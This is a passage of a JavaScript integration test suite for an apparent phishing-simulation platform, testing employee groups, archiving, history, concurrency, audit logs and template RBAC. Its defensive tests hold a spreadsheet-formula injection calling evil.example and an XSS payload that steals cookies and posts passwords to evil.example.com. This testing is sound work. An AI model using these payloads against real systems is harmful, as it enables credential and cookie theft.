  assert(imported.status === 201 && imported.body.successCount === 2 && imported.body.errors.length === 1 && imported.body.errors[0].row === 3 && /trop long/.test(imported.body.errors[0].message), `an oversized name in a CSV is a row error on line 3, the rest is imported (got ${imported.status} ${JSON.stringify(imported.body?.errors)})`);
}

async function testDepartmentGroups(orgA, orgB) {
  console.log('\nDepartments: an employee attribute, and automatic groups that follow it');
  const T = orgA.accessToken;
  const stamp = Date.now();
  const FIN = `Finance ${stamp}`;
  const RH = `RH ${stamp}`;
  const add = async (label, department) => (await api('/employees', { method: 'POST', body: JSON.stringify({ email: `dept-${label}-${stamp}@example.com`, firstName: 'Dept', lastName: label, ...(department !== undefined ? { department } : {}) }) }, T)).body;
  const members = async (groupId) => (await api(`/employees?groupId=${groupId}&page=1&limit=200`, {}, T)).body.items.map((e) => e.id).sort();
  const groupOf = async (id) => (await api('/groups', {}, T)).body.find((g) => g.id === id);

  const f1 = await add('f1', `  ${FIN}  `);
  const f2 = await add('f2', FIN.toUpperCase());
  const r1 = await add('r1', RH);
  const none = await add('none');
  assert(f1.department === FIN, `the department is stored tidied (got "${f1.department}")`);
  const deps = (await api('/groups/departments', {}, T)).body;
  const fin = deps.find((d) => d.department.toLowerCase() === FIN.toLowerCase());
  assert(fin?.count === 2 && fin.group === null, `departments are listed merged without regard to case, with their head count (got ${JSON.stringify(fin)})`);

  // --- an automatic group ---
  const created = await api('/groups', { method: 'POST', body: JSON.stringify({ name: `Auto ${FIN}`, departmentRule: FIN.toLowerCase() }) }, T);
  assert(created.status === 201 && created.body.departmentRule && created.body.memberCount === 2, `an automatic group is created already filled with its department (got ${created.status}, ${created.body?.memberCount} members)`);
  const gFin = created.body.id;
  assert(JSON.stringify(await members(gFin)) === JSON.stringify([f1.id, f2.id].sort()), 'exactly the two people of that department');
  assert((await api('/groups', { method: 'POST', body: JSON.stringify({ name: `Doublon ${stamp}`, departmentRule: FIN }) }, T)).status === 409, 'one automatic group per department (409)');
  assert((await api('/groups', { method: 'POST', body: JSON.stringify({ name: `Vide ${stamp}`, departmentRule: '   ' }) }, T)).status === 400, 'an empty department is refused');

  // --- it follows the people ---
  await api(`/employees/${r1.id}`, { method: 'PATCH', body: JSON.stringify({ department: FIN }) }, T);
  assert((await members(gFin)).includes(r1.id), 'someone moved to that department joins the group at once');
  await api(`/employees/${f2.id}`, { method: 'PATCH', body: JSON.stringify({ department: '' }) }, T);
  assert(!(await members(gFin)).includes(f2.id), 'someone whose department is cleared leaves it');
  const late = await add('late', FIN);
  assert((await members(gFin)).includes(late.id), 'a newcomer of that department is in it from the start');
  const imported = await api('/employees/import', { method: 'POST', body: JSON.stringify({ csv: `email,first_name,last_name,department\n${none.email},Dept,none,${FIN}\ndept-csv-${stamp}@example.com,Csv,New,${FIN}\ndept-csv2-${stamp}@example.com,Csv,Other,${RH}` }) }, T);
  assert(imported.body?.successCount === 3 && imported.body.errors.length === 0, `a CSV with a department column sets it for new people and updates it for people already here (got ${JSON.stringify(imported.body?.errors)})`);
  const finNow = await members(gFin);
  assert(finNow.includes(none.id) && finNow.length === 5, `both join the group (got ${finNow.length} members)`);

  // --- members can't be edited by hand, and hand edits elsewhere don't drop them ---
  assert((await api('/employees/bulk/groups', { method: 'POST', body: JSON.stringify({ employeeIds: [f2.id], addGroupIds: [gFin] }) }, T)).status === 400, 'adding someone to an automatic group by hand is refused');
  assert((await api('/employees/bulk/groups', { method: 'POST', body: JSON.stringify({ employeeIds: [f1.id], removeGroupIds: [gFin] }) }, T)).status === 400, 'and so is removing someone');
  const { body: manual } = await api('/groups', { method: 'POST', body: JSON.stringify({ name: `Manuel ${stamp}` }) }, T);
  await api(`/employees/${f1.id}`, { method: 'PATCH', body: JSON.stringify({ groupIds: [manual.id] }) }, T);
  const f1Groups = (await api(`/employees/${f1.id}`, {}, T)).body.groups.map((g) => g.id).sort();
  assert(JSON.stringify(f1Groups) === JSON.stringify([gFin, manual.id].sort()), 'saving the hand-picked groups of a person keeps their automatic group');
  await api(`/employees/${f1.id}`, { method: 'PATCH', body: JSON.stringify({ groupIds: [] }) }, T);
  assert(JSON.stringify((await api(`/employees/${f1.id}`, {}, T)).body.groups.map((g) => g.id)) === JSON.stringify([gFin]), 'clearing them leaves the automatic group alone');

  // --- one click: a group for every department without one ---
  const bulk = await api('/groups/from-departments', { method: 'POST', body: JSON.stringify({ departments: [FIN, RH] }) }, T);
  const gRh = bulk.body?.created?.[0];
  assert(bulk.status === 201 && bulk.body.created.length === 1 && gRh.memberCount === 1 && bulk.body.skipped.length === 1, `"create the missing groups" creates RH and skips Finance, which already has one (got ${JSON.stringify(bulk.body)})`);
  assert((await groupOf(gRh.id)).departmentRule === RH, 'the new group is automatic too');
  assert((await api('/groups/departments', {}, T)).body.filter((d) => [FIN, RH].map((x) => x.toLowerCase()).includes(d.department.toLowerCase())).every((d) => d.group), 'both departments now show their group');

  // --- the rest of the product sees an ordinary group ---
  assert((await api(`/employees?search=${encodeURIComponent(RH)}&page=1&limit=50`, {}, T)).body.total === 1, 'the employee search also matches the department');
  const csvExport = await fetch(`${API_URL}/employees/export.csv?groupId=${gFin}`, { headers: { Authorization: `Bearer ${T}` } });
  const exportText = await csvExport.text();
  assert(exportText.split('\n')[0].includes('Département') && exportText.includes(FIN), 'the CSV export carries the department');
  await api(`/employees/${late.id}`, { method: 'PATCH', body: JSON.stringify({ status: 'INACTIVE' }) }, T);
  const { body: scenarios } = await api('/scenarios', {}, T);
  const campaign = await api('/campaigns', { method: 'POST', body: JSON.stringify({ name: `Dept ${stamp}`, objective: 'REDUCE_CLICKS', scenarioId: scenarios[0]?.id, groupIds: [gFin] }) }, T);
  assert(campaign.body?.recipientCount === 4, `a campaign aimed at the department group reaches its active members (got ${campaign.body?.recipientCount}, expected 4 of 5)`);
  await api(`/campaigns/${campaign.body.id}`, { method: 'DELETE' }, T);

  // --- GDPR erasure takes the department and the membership away for good ---
  await api(`/employees/${r1.id}/erase`, { method: 'POST' }, T);
  await api(`/employees/${f1.id}`, { method: 'PATCH', body: JSON.stringify({ department: FIN }) }, T);
  assert(!(await members(gFin)).includes(r1.id), 'an erased person is not put back into the department group by a later refresh');

  // --- isolation ---
  assert(!JSON.stringify((await api('/groups/departments', {}, orgB.accessToken)).body).includes(String(stamp)), "organisation B never sees organisation A's departments");
  const foreign = await api('/groups/from-departments', { method: 'POST', body: JSON.stringify({ departments: [FIN] }) }, orgB.accessToken);
  assert(foreign.status === 201 && foreign.body.created[0]?.memberCount === 0, "a group B creates for the same department name holds none of A's people");
  await api(`/groups/${foreign.body.created[0].id}`, { method: 'DELETE' }, orgB.accessToken);

  // --- deleting the group never touches the people ---
  await api(`/groups/${gFin}`, { method: 'DELETE' }, T);
  await api(`/groups/${gRh.id}`, { method: 'DELETE' }, T);
  await api(`/groups/${manual.id}`, { method: 'DELETE' }, T);
  assert((await api(`/employees/${f1.id}`, {}, T)).body.department === FIN, 'deleting an automatic group keeps everyone and their department');
}

async function testArchivedEmployees(orgA, orgB) {
  console.log('\nArchived employees: visible in their own view, restorable with everything they had');
  const T = orgA.accessToken;
  const stamp = Date.now();
  const add = async (label, extra = {}) => (await api('/employees', { method: 'POST', body: JSON.stringify({ email: `arch-${label}-${stamp}@example.com`, firstName: 'Arch', lastName: `${label}${stamp}`, ...extra }) }, T)).body;
  const { body: team } = await api('/groups', { method: 'POST', body: JSON.stringify({ name: `Archive team ${stamp}` }) }, T);
  const DEPT = `Archives ${stamp}`;
  const { body: auto } = await api('/groups', { method: 'POST', body: JSON.stringify({ name: `Auto ${DEPT}`, departmentRule: DEPT }) }, T);
  const p1 = await add('p1', { groupIds: [team.id], department: DEPT });
  const p2 = await add('p2');
  const p3 = await add('p3');
  const gone = await add('gone');
  const { body: scenarios } = await api('/scenarios', {}, T);
  const { body: campaign } = await api('/campaigns', { method: 'POST', body: JSON.stringify({ name: `Archive history ${stamp}`, objective: 'REDUCE_CLICKS', scenarioId: scenarios[0]?.id, employeeIds: [p1.id] }) }, T);
  const before = (await api('/employees/stats', {}, T)).body.archived;

  await api(`/employees/${p1.id}`, { method: 'DELETE' }, T);
  await api('/employees/bulk/delete', { method: 'POST', body: JSON.stringify({ employeeIds: [p2.id, p3.id] }) }, T);
  await api(`/employees/${gone.id}/erase`, { method: 'POST' }, T);

  // --- visible, in their own view only ---
  assert((await api('/employees/stats', {}, T)).body.archived === before + 3, 'the archive count follows deletions (erased people are not counted)');
  const archivedList = (await api(`/employees?status=ARCHIVED&search=${stamp}&page=1&limit=50`, {}, T)).body;
  const ids = archivedList.items.map((e) => e.id);
  assert([p1.id, p2.id, p3.id].every((id) => ids.includes(id)) && !ids.includes(gone.id), 'the "Archivés" view lists deleted people, never erased ones');
  assert(archivedList.items.every((e) => e.deletedAt), 'each archived row says when it was deleted');
  assert(!(await api(`/employees?search=${stamp}&page=1&limit=50`, {}, T)).body.items.some((e) => [p1.id, p2.id, p3.id].includes(e.id)), 'they stay out of the current list');
  assert((await api(`/employees/ids?status=ARCHIVED&search=${stamp}`, {}, T)).body.ids.length === 3, '"select every result" works in the archive too');
  const exported = await (await fetch(`${API_URL}/employees/export.csv?status=ARCHIVED&search=${stamp}`, { headers: { Authorization: `Bearer ${T}` } })).text();
  assert(exported.includes(p1.email) && !exported.includes(`arch-gone-${stamp}`), 'and so does the export');

  // --- restore one: back with everything ---
  const restored = await api(`/employees/${p1.id}/restore`, { method: 'POST' }, T);
  assert(restored.status === 201 && restored.body.restored === 1, `an archived person can be restored (got ${restored.status})`);
  const back = (await api(`/employees/${p1.id}`, {}, T)).body;
  assert(back.status === 'ACTIVE' && back.department === DEPT, 'they come back active, department kept');
  assert([team.id, auto.id].every((g) => back.groups.some((x) => x.id === g)), 'with their hand-picked and automatic groups');
  assert((await api(`/employees/${p1.id}/history`, {}, T)).body.campaigns.some((c) => c.campaignId === campaign.id), 'and their campaign history');

  // --- restore several at once ---
  const bulk = await api('/employees/bulk/restore', { method: 'POST', body: JSON.stringify({ employeeIds: [p2.id, p3.id] }) }, T);
  assert(bulk.status === 201 && bulk.body.restored === 2, 'several can be restored in one go');
  assert((await api('/employees/stats', {}, T)).body.archived === before, 'the archive is empty again');

  // --- only archived people of the organisation, and only with the right permission ---
  assert((await api(`/employees/${p1.id}/restore`, { method: 'POST' }, T)).status === 409, 'restoring someone who is already back is a 409 (already restored)');
  assert((await api(`/employees/${gone.id}/restore`, { method: 'POST' }, T)).status === 404, 'an erased person can never be restored');
  assert((await api('/employees/bulk/restore', { method: 'POST', body: JSON.stringify({ employeeIds: [p2.id, gone.id] }) }, T)).status === 404, 'a batch with one non-restorable person restores nobody');
  assert((await api('/employees/not-a-uuid/restore', { method: 'POST' }, T)).status === 400, 'a malformed id is a 400');
  await api(`/employees/${p2.id}`, { method: 'DELETE' }, T);
  assert((await api(`/employees/${p2.id}/restore`, { method: 'POST' }, orgB.accessToken)).status === 404, "organisation B cannot restore organisation A's people");
  assert(!(await api('/employees?status=ARCHIVED&page=1&limit=200', {}, orgB.accessToken)).body.items.some((e) => e.id === p2.id), "nor see them in its archive");
  const email = `arch-analyst-${stamp}@example.com`;
  await createMember({ firstName: 'Arch', lastName: 'Analyst', email, password: 'Password123!', role: 'ANALYST' }, T);
  const analyst = await login(email, 'Password123!');
  assert((await api('/employees?status=ARCHIVED&page=1&limit=5', {}, analyst.accessToken)).status === 200, 'an analyst can look at the archive');
  assert((await api(`/employees/${p2.id}/restore`, { method: 'POST' }, analyst.accessToken)).status === 403, 'but restoring needs the right to add people (403)');
  await api(`/employees/${p2.id}/restore`, { method: 'POST' }, T);
  await api(`/campaigns/${campaign.id}`, { method: 'DELETE' }, T);
  for (const g of [team.id, auto.id]) await api(`/groups/${g}`, { method: 'DELETE' }, T);
}

async function testEmployeeHistory(orgA, orgB) {
  console.log('\nEmployee history: who changed what, when — from the profile, bulk actions, CSV, groups');
  const T = orgA.accessToken;
  const stamp = Date.now();
  const events = async (id, token = T) => (await api(`/employees/${id}/events`, {}, token)).body;
  const latest = async (id) => (await events(id)).items[0];
  const DEPT = `Hist ${stamp}`;
  const { body: auto } = await api('/groups', { method: 'POST', body: JSON.stringify({ name: `Auto ${DEPT}`, departmentRule: DEPT }) }, T);
  const { body: team } = await api('/groups', { method: 'POST', body: JSON.stringify({ name: `Team ${stamp}` }) }, T);
  const { body: p } = await api('/employees', { method: 'POST', body: JSON.stringify({ email: `hist-${stamp}@example.com`, firstName: 'Ana', lastName: 'Lima', department: DEPT, groupIds: [team.id] }) }, T);

  // --- creation: by whom, with what ---
  let list = (await events(p.id)).items;
  const created = list.find((e) => e.action === 'CREATED');
  assert(created && created.source === 'USER' && created.actor?.email === orgA.user.email && created.actor.name, `the creation is recorded with its author, shown by name (got ${JSON.stringify(created?.actor)})`);
  assert(created.changes.fields.firstName.to === 'Ana' && created.changes.fields.department.to === DEPT && created.changes.groupsAdded.some((g) => g.name === `Team ${stamp}`), 'with the values set and the group chosen');
  assert(list.some((e) => e.source === 'AUTOMATIC' && e.changes.reason === 'DEPARTMENT_RULE' && e.changes.groupsAdded?.some((g) => g.id === auto.id)), 'joining the department group is recorded as automatic');

  // --- an edit: before → after, nothing when nothing changes ---
  await api(`/employees/${p.id}`, { method: 'PATCH', body: JSON.stringify({ firstName: 'Anna', department: `Autre ${stamp}` }) }, T);
  list = (await events(p.id)).items;
  const updated = list.find((e) => e.action === 'UPDATED');
  assert(updated?.changes.fields.firstName.from === 'Ana' && updated.changes.fields.firstName.to === 'Anna' && updated.changes.fields.department.from === DEPT, 'an edit keeps before and after of each field');
  assert(!('lastName' in updated.changes.fields), 'fields left as they were are not listed');
  assert(list.some((e) => e.source === 'AUTOMATIC' && e.changes.groupsRemoved?.some((g) => g.id === auto.id)), 'leaving the department group is recorded too');
  const count = (await events(p.id)).items.length;
  await api(`/employees/${p.id}`, { method: 'PATCH', body: JSON.stringify({ firstName: 'Anna' }) }, T);
  assert((await events(p.id)).items.length === count, 'saving without any change adds no line');

  // --- bulk actions: one line per person ---
  await api('/employees/bulk/status', { method: 'POST', body: JSON.stringify({ employeeIds: [p.id], status: 'INACTIVE' }) }, T);
  const status = await latest(p.id);
  assert(status.action === 'STATUS_CHANGED' && status.changes.fields.status.from === 'ACTIVE' && status.changes.fields.status.to === 'INACTIVE', 'a bulk deactivation is in the person\'s history');
  await api('/employees/bulk/status', { method: 'POST', body: JSON.stringify({ employeeIds: [p.id], status: 'INACTIVE' }) }, T);
  assert((await latest(p.id)).id === status.id, 'repeating it changes nothing, so it adds nothing');
  const { body: other } = await api('/groups', { method: 'POST', body: JSON.stringify({ name: `Other ${stamp}` }) }, T);
  await api('/employees/bulk/groups', { method: 'POST', body: JSON.stringify({ employeeIds: [p.id], addGroupIds: [other.id], removeGroupIds: [team.id] }) }, T);
  const moved = await latest(p.id);
  assert(moved.action === 'GROUPS_CHANGED' && moved.changes.groupsAdded[0]?.name === `Other ${stamp}` && moved.changes.groupsRemoved[0]?.name === `Team ${stamp}`, 'a bulk group change names the groups gained and lost');

  // --- CSV import ---
  await api('/employees/import', { method: 'POST', body: JSON.stringify({ csv: `email,department\n${p.email},${DEPT}` }) }, T);
  const imported = (await events(p.id)).items.find((e) => e.source === 'IMPORT');
  assert(imported?.action === 'UPDATED' && imported.changes.fields.department.to === DEPT && imported.actor?.email === orgA.user.email, 'a department set by a CSV import says so, and who imported it');

  // --- archive / restore, and a deleted group ---
  await api(`/employees/${p.id}`, { method: 'DELETE' }, T);
  await api(`/employees/${p.id}/restore`, { method: 'POST' }, T);
  list = (await events(p.id)).items;
  assert(list[0].action === 'RESTORED' && list[1].action === 'ARCHIVED', 'deletion and restoration are both recorded');
  await api(`/groups/${other.id}`, { method: 'DELETE' }, T);
  const dropped = await latest(p.id);
  assert(dropped.changes.reason === 'GROUP_DELETED' && dropped.changes.groupsRemoved[0]?.name === `Other ${stamp}`, 'losing a group because it was deleted is recorded, with the group\'s name');

  // --- reading: paged, same visibility as the profile ---
  const page = await events(p.id);
  assert(Array.isArray(page.items) && page.nextOffset === null, 'fewer than 50 lines: a single page');
  assert((await api(`/employees/${p.id}/events`, {}, orgB.accessToken)).status === 404, "organisation B cannot read organisation A's history");
  assert((await api('/employees/not-a-uuid/events', {}, T)).status === 400, 'a malformed id is a 400');
  const email = `hist-analyst-${stamp}@example.com`;
  await createMember({ firstName: 'Hist', lastName: 'Analyst', email, password: 'Password123!', role: 'ANALYST' }, T);
  const analyst = await login(email, 'Password123!');
  assert((await api(`/employees/${p.id}/events`, {}, analyst.accessToken)).status === 200, 'whoever can see the profile can see its history');

  // --- GDPR erasure takes the history (it holds former values) ---
  await api(`/employees/${p.id}/erase`, { method: 'POST' }, T);
  assert((await api(`/employees/${p.id}/events`, {}, T)).status === 404, 'an erased person has no history left to read');
  for (const g of [auto.id, team.id]) await api(`/groups/${g}`, { method: 'DELETE' }, T);
}

async function testCsvGuardAndAuditDetails(orgA) {
  console.log('\nCSV exports cannot carry formulas; the audit log says what changed, without personal values');
  const T = orgA.accessToken;
  const stamp = Date.now();
  const formula = '=HYPERLINK("http://evil.example","clic")';
  const { body: evil } = await api('/employees', { method: 'POST', body: JSON.stringify({ email: `csv-${stamp}@example.com`, firstName: formula, lastName: `+Plus${stamp}` }) }, T);

  // --- M1: no formula reaches a spreadsheet ---
  const employeesCsv = await (await fetch(`${API_URL}/employees/export.csv?search=${stamp}`, { headers: { Authorization: `Bearer ${T}` } })).text();
  assert(employeesCsv.includes(`"'=HYPERLINK(""http://evil.example"",""clic"")"`) && employeesCsv.includes(`'+Plus${stamp}`), 'the employee export prefixes formula-like cells with an apostrophe');
  assert(!/(^|,)"?[=+@]/m.test(employeesCsv.split('\n').slice(1).join('\n')), 'no exported cell starts with = + or @');
  const { body: scenarios } = await api('/scenarios', {}, T);
  const { body: campaign } = await api('/campaigns', { method: 'POST', body: JSON.stringify({ name: `CSV ${stamp}`, objective: 'REDUCE_CLICKS', scenarioId: scenarios[0]?.id, employeeIds: [evil.id] }) }, T);
  const campaignCsv = await (await fetch(`${API_URL}/campaigns/${campaign.id}/report/export.csv`, { headers: { Authorization: `Bearer ${T}` } })).text();
  assert(campaignCsv.includes("'=HYPERLINK") && !campaignCsv.includes('",=HYPERLINK') && !campaignCsv.includes('"=HYPERLINK'), 'so does the campaign recipients export');
  // S1: that CSV is nominative — "may export" without "may see individual data" must not get it.
  const { body: exportOnly } = await api('/custom-roles', { method: 'POST', body: JSON.stringify({ name: `Export seul ${stamp}`, permissions: ['reports.view', 'reports.export', 'campaigns.view'] }) }, T);
  const exporterEmail = `csv-exporter-${stamp}@example.com`;
  await createMember({ firstName: 'Csv', lastName: 'Exporter', email: exporterEmail, password: 'Password123!', role: 'ANALYST', customRoleId: exportOnly.id }, T);
  const exporter = await login(exporterEmail, 'Password123!');
  assert((await fetch(`${API_URL}/campaigns/${campaign.id}/report/export.csv`, { headers: { Authorization: `Bearer ${exporter.accessToken}` } })).status === 403, 'the nominative campaign CSV needs the individual-data permission too (export alone → 403)');
  await api(`/campaigns/${campaign.id}`, { method: 'DELETE' }, T);

  // --- M3: what changed, for each action ---
  const { body: g } = await api('/groups', { method: 'POST', body: JSON.stringify({ name: `Audit ${stamp}` }) }, T);
  await api(`/employees/${evil.id}`, { method: 'PATCH', body: JSON.stringify({ firstName: `Clean${stamp}`, status: 'INACTIVE', groupIds: [g.id] }) }, T);
  await api('/employees/bulk/status', { method: 'POST', body: JSON.stringify({ employeeIds: [evil.id], status: 'ACTIVE' }) }, T);
  await api('/employees/bulk/groups', { method: 'POST', body: JSON.stringify({ employeeIds: [evil.id], removeGroupIds: [g.id] }) }, T);
  await api(`/employees/${evil.id}`, { method: 'DELETE' }, T);
  const log = (await api('/audit-log?limit=100', {}, T)).body.items;
  const find = (action) => log.find((e) => e.action === action && (e.resourceId === evil.id || (e.metadata?.employeeIds ?? []).includes(evil.id)));
  const updated = find('EMPLOYEE_UPDATED');
  assert(updated && updated.metadata.fields.includes('firstName') && updated.metadata.status?.from === 'ACTIVE' && updated.metadata.status?.to === 'INACTIVE' && updated.metadata.groupsAdded?.includes(`Audit ${stamp}`), `an update says which fields changed, the status before → after and the groups gained (got ${JSON.stringify(updated?.metadata)})`);
  assert(!JSON.stringify(log).includes(`Clean${stamp}`) && !JSON.stringify(log).includes('HYPERLINK'), 'but never a personal value (old or new name): the audit log outlives a GDPR erasure');
  const bulkStatus = find('EMPLOYEE_BULK_STATUS_UPDATED');
  assert(bulkStatus?.metadata.employeeIds?.includes(evil.id) && bulkStatus.metadata.changed === 1 && bulkStatus.metadata.status?.to === 'ACTIVE', 'a bulk status change lists exactly who changed');
  const bulkGroups = find('EMPLOYEE_BULK_GROUPS_UPDATED');
  assert(bulkGroups?.metadata.groupsRemoved?.includes(`Audit ${stamp}`) && bulkGroups.metadata.employeeIds?.includes(evil.id), 'a bulk group change names the groups and the people concerned');
  const deleted = find('EMPLOYEE_DELETED');
  assert(deleted?.metadata.archived === true && deleted.metadata.status?.to === 'INACTIVE', 'a deletion says it archived the person, with the status change');
  const created = find('EMPLOYEE_CREATED');
  assert(created?.metadata.fields?.includes('email') && !JSON.stringify(created.metadata).includes('@'), 'a creation lists the fields filled in, without their values');

  // --- M2: an import's audit entry gives its breakdown ---
  await api('/employees/import', { method: 'POST', body: JSON.stringify({ csv: `email,first_name,last_name\ncsv-${stamp}@example.com,A,B\nnew-${stamp}@example.com,N,W` }) }, T);
  const imported = (await api('/audit-log?limit=20', {}, T)).body.items.find((e) => e.action === 'EMPLOYEE_IMPORTED');
  assert(imported?.metadata.created === 1 && imported.metadata.restored === 1 && imported.metadata.departmentUpdated === 0, `an import's audit entry says how many were created, restored and updated (got ${JSON.stringify(imported?.metadata)})`);
  await api(`/groups/${g.id}`, { method: 'DELETE' }, T);
}

async function testConcurrentWrites(orgA) {
  console.log('\nSimultaneous writes: one wins, the others get a clean 409 — never a 500, never a double');
  const T = orgA.accessToken;
  const stamp = Date.now();
  const burst = async (n, call) => (await Promise.all(Array.from({ length: n }, call))).map((r) => r.status).sort();
  const oneWins = (statuses, ok) => statuses.filter((s) => s === ok).length === 1 && statuses.every((s) => s === ok || s === 409);

  const created = await burst(8, () => api('/employees', { method: 'POST', body: JSON.stringify({ email: `conc-${stamp}@example.com`, firstName: 'C', lastName: 'C' }) }, T));
  assert(oneWins(created, 201), `8 simultaneous additions of one address: one 201, the rest 409 (got ${created})`);

  const { body: p } = await api('/employees', { method: 'POST', body: JSON.stringify({ email: `conc-arch-${stamp}@example.com`, firstName: 'A', lastName: 'R' }) }, T);
  await api(`/employees/${p.id}`, { method: 'DELETE' }, T);
  const readded = await burst(5, () => api('/employees', { method: 'POST', body: JSON.stringify({ email: `conc-arch-${stamp}@example.com`, firstName: 'A', lastName: 'R' }) }, T));
  assert(oneWins(readded, 201), `5 simultaneous re-additions of an archived address restore the person once (got ${readded})`);
  await api(`/employees/${p.id}`, { method: 'DELETE' }, T);
  const restored = await burst(5, () => api(`/employees/${p.id}/restore`, { method: 'POST' }, T));
  assert(oneWins(restored, 201), `5 simultaneous restores: one restores, the others say it is already done (got ${restored})`);
  const restoredLines = (await api(`/employees/${p.id}/events`, {}, T)).body.items.filter((e) => e.action === 'RESTORED').length;
  assert(restoredLines === 2, `the history shows exactly one restoration per real restore (got ${restoredLines} for 2 restores)`);

  const groupsMade = await burst(5, () => api('/groups', { method: 'POST', body: JSON.stringify({ name: `Conc ${stamp}` }) }, T));
  assert(oneWins(groupsMade, 201), `5 simultaneous groups with one name: one 201, the rest 409 (got ${groupsMade})`);
  const autoMade = await burst(5, (_, i) => api('/groups', { method: 'POST', body: JSON.stringify({ name: `Conc auto ${stamp} ${i}`, departmentRule: `Conc dept ${stamp}` }) }, T));
  assert(oneWins(autoMade, 201), `5 simultaneous automatic groups for one department: one 201, the rest 409 (got ${autoMade})`);
  const { body: g1 } = await api('/groups', { method: 'POST', body: JSON.stringify({ name: `Conc A ${stamp}` }) }, T);
  const { body: g2 } = await api('/groups', { method: 'POST', body: JSON.stringify({ name: `Conc B ${stamp}` }) }, T);
  const renamed = (await Promise.all([g1, g2].map((g) => api(`/groups/${g.id}`, { method: 'PATCH', body: JSON.stringify({ name: `Conc same ${stamp}` }) }, T)))).map((r) => r.status).sort();
  assert(oneWins(renamed, 200), `two groups renamed onto one name at once: one 200, one 409 (got ${renamed})`);
  for (const g of (await api('/groups', {}, T)).body.filter((x) => x.name.includes(String(stamp)))) await api(`/groups/${g.id}`, { method: 'DELETE' }, T);
}

async function testTemplateIsolationAndRbac(orgA, orgB) {
  console.log('\nPage/email template isolation, RBAC and sanitization');
  const stamp = Date.now();

  const maliciousBody = '<div onclick="alert(1)">Hello</div><script>alert(document.cookie)</script><form action="https://evil.example.com/collect" method="post"><input name="password" type="password" /></form>';

  const { status: createStatus, body: template } = await api(
    '/page-templates',
    { method: 'POST', body: JSON.stringify({ name: `Template ${stamp}`, category: 'Général', contentType: 'HTML', body: maliciousBody }) },
    orgA.accessToken,
  );
  assert(createStatus === 201 || createStatus === 200, 'org A can create a custom page template');
  assert(!template.body.includes('<script'), 'stored template body has <script> stripped by server-side sanitization');
  assert(!template.body.includes('onclick'), 'stored template body has inline event handler attributes stripped');

  const { status: crossReadStatus } = await api(`/page-templates/${template.id}`, {}, orgB.accessToken);
  assert(crossReadStatus === 404, "org B cannot read org A's private page template");

  const { status: crossUpdateStatus } = await api(
    `/page-templates/${template.id}`,
    { method: 'PATCH', body: JSON.stringify({ name: 'Hijacked', category: 'Général', contentType: 'HTML', body: '<p>hijacked</p>' }) },
    orgB.accessToken,
  );
  assert(crossUpdateStatus === 404, "org B cannot modify org A's private page template");

  const { body: orgBLibrary } = await api('/page-templates', {}, orgB.accessToken);
  assert(!orgBLibrary.some((t) => t.id === template.id), "org A's private template never appears in org B's library listing");

  const { body: emailTemplates } = await api('/email-templates', {}, orgA.accessToken);
  assert(emailTemplates.some((t) => t.organizationId === null), 'system email templates are visible to every organization');

  const analyst = await login('analyst@humely.io', 'password');
  const { status: analystCreateStatus } = await api(
    '/page-templates',
    { method: 'POST', body: JSON.stringify({ name: 'Blocked', category: 'Général', contentType: 'HTML', body: '<p>x</p>' }) },
    analyst.accessToken,
  );
  assert(analystCreateStatus === 403, 'ANALYST cannot create a page template');

  const { status: adminAsTenantStatus } = await api('/admin/page-templates', {}, orgA.accessToken);
  assert(adminAsTenantStatus === 403, 'a regular tenant OWNER cannot access the platform-admin template endpoints');
}

async function testTemplateLifecycleAndCampaignIntegration(orgA) {
  console.log('\nTemplate lifecycle (CRUD, duplicate, draft status) and campaign integration');
  const stamp = Date.now();

  // --- full CRUD lifecycle ---
  const { status: createStatus, body: created } = await api(
    '/email-templates',
    { method: 'POST', body: JSON.stringify({ name: `Lifecycle ${stamp}`, subject: 'Sujet initial', category: 'Général', contentType: 'HTML', body: '<p>{{first_name}}</p>' }) },
    orgA.accessToken,
  );
  assert(createStatus === 201 || createStatus === 200, 'email template created via API');
  assert(created.organizationId, 'created template is tied to the creating organization');

  const { status: getStatus, body: fetched } = await api(`/email-templates/${created.id}`, {}, orgA.accessToken);
  assert(getStatus === 200 && fetched.id === created.id, 'created template can be fetched back by ID (real persistence, not just an in-memory response)');

  const { body: listAfterCreate } = await api('/email-templates', {}, orgA.accessToken);
  assert(listAfterCreate.some((t) => t.id === created.id), 'created template appears in the organization’s library listing');

  const { status: updateStatus, body: updated } = await api(
    `/email-templates/${created.id}`,
    { method: 'PATCH', body: JSON.stringify({ name: `Lifecycle ${stamp} (modifié)`, subject: 'Sujet modifié', category: 'Général', contentType: 'HTML', body: '<p>{{last_name}}</p>' }) },
    orgA.accessToken,
  );
  assert(updateStatus === 200 && updated.subject === 'Sujet modifié', 'template update persists (subject changed)');

  const { body: refetched } = await api(`/email-templates/${created.id}`, {}, orgA.accessToken);
  assert(refetched.subject === 'Sujet modifié', 'update is durable across a fresh GET (real DB write, not just echoed back)');

  const { status: duplicateStatus, body: duplicate } = await api(`/email-templates/${created.id}/duplicate`, { method: 'POST' }, orgA.accessToken);
  assert(duplicateStatus === 201 || duplicateStatus === 200, 'template duplication creates a new record');
  assert(duplicate.id !== created.id && duplicate.body === refetched.body, 'duplicate is a distinct row with copied content');

  // --- draft (isActive: false) status ---
  const { body: draftTemplate } = await api(
    '/email-templates',
    { method: 'POST', body: JSON.stringify({ name: `Draft ${stamp}`, subject: 'Draft subject', category: 'Général', contentType: 'HTML', body: '<p>draft</p>', isActive: false }) },
    orgA.accessToken,
  );
  assert(draftTemplate.isActive === false, 'a template can be saved as a draft (isActive: false)');

  const { body: activeOnlyList } = await api('/email-templates?activeOnly=true', {}, orgA.accessToken);
  assert(!activeOnlyList.some((t) => t.id === draftTemplate.id), 'a draft template is excluded from the activeOnly listing used by the campaign picker');
  const { body: fullList } = await api('/email-templates', {}, orgA.accessToken);
  assert(fullList.some((t) => t.id === draftTemplate.id), 'a draft template still appears in the organization’s own full library (so it can be finished/published later)');

  // --- draft template cannot be used to launch a campaign ---
  const { body: employees } = await api('/employees', {}, orgA.accessToken);
  const employee = employees.data[0];
  const { status: draftCampaignCreateStatus, body: draftCampaign } = await api(
    '/campaigns',
    { method: 'POST', body: JSON.stringify({ name: `Draft-blocked ${stamp}`, objective: 'REDUCE_CLICKS', emailTemplateId: draftTemplate.id, employeeIds: [employee.id] }) },
    orgA.accessToken,
  );
  assert(draftCampaignCreateStatus === 400, `creating a campaign with a draft email template is rejected (got ${draftCampaignCreateStatus}: ${JSON.stringify(draftCampaign)})`);

  // --- "Option A" fully-custom campaign: no scenario at all, only a (now-active) email template ---
  const { status: noContentStatus } = await api(
    '/campaigns',
